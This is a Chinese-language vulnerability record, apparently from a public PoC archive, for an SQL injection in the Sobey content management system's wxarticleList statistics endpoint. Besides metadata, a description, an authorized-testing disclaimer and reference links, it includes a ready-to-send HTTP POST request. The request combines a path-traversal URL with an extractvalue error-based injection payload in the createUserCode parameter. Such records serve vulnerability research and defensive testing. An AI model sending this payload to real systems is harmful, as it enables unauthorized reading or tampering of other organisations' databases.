---
title: 索贝内容管理系统 /sobey-mchEditor/mch/statistics/wxarticleList SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,HW-2025
vendor: 索贝
product: 索贝内容管理系统
published: '2025-07-26'
poc: Public
language: http
source: https://gobysec.net/updates#Sobey
biupoc_url: https://poc.biu.life/ti/iBPAF7cy0-XA0S1tvJ3hOKBvXBqByv8l7JXdrjBla_XdhBxGBCpFFDEg_YeOldD5feY5eyVEXwxz-c4BKGhkwcFMrfBbv_GJkGXuFoob7_ygWBxW-165A5kA99qU05iGe69hhTrqwhIBODgOD_fy
references:
- https://mrxn.net/jswz/sobey-statistics-wxarticleList-sqli.html
- https://ddpoc.com/DVB-2025-9937.html
- https://nosec.org/m/share/5906.html
- https://cn-sec.com/archives/4298672.html
- https://www.xtcaq.com/nd.jsp?id=9442
- https://mrxn.net/jswz/page/11
- https://mrxn.net/record/202508
---

# 索贝内容管理系统 /sobey-mchEditor/mch/statistics/wxarticleList SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iBPAF7cy0-XA0S1tvJ3hOKBvXBqByv8l7JXdrjBla_XdhBxGBCpFFDEg_YeOldD5feY5eyVEXwxz-c4BKGhkwcFMrfBbv_GJkGXuFoob7_ygWBxW-165A5kA99qU05iGe69hhTrqwhIBODgOD_fy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：索贝内容管理系统
- **收录日期**：2025-07-26
- **PoC 状态**：Public

## 描述

索贝内容管理系统是一款广泛应用于内容管理领域的软件，提供高效的内容存储、管理和分发功能。该系统的 /sobey-mchEditor/mch/statistics/wxarticleList 接口存在SQL注入漏洞，攻击者可以通过发送特制的请求，利用该漏洞获取数据库中的敏感信息，可能导致数据泄露、篡改或系统控制等严重后果。

## PoC

```http
POST /sobey-mchEditor/mch/statistics/js/../wxarticleList HTTP/1.1

createUserCode=1'+and+extractvalue(1,concat(0x7e,@version))+and '1'='1&token=1&siteCode=1
```

独立文件：[`pocs/2025/2025_索贝内容管理系统-sobey-mcheditor-mch-statistics-wxarticlelist-sql-注入漏洞.http`](../../pocs/2025/2025_索贝内容管理系统-sobey-mcheditor-mch-statistics-wxarticlelist-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Sobey
- https://mrxn.net/jswz/sobey-statistics-wxarticleList-sqli.html
- https://ddpoc.com/DVB-2025-9937.html
- https://nosec.org/m/share/5906.html
- https://cn-sec.com/archives/4298672.html
- https://www.xtcaq.com/nd.jsp?id=9442
- https://mrxn.net/jswz/page/11
- https://mrxn.net/record/202508
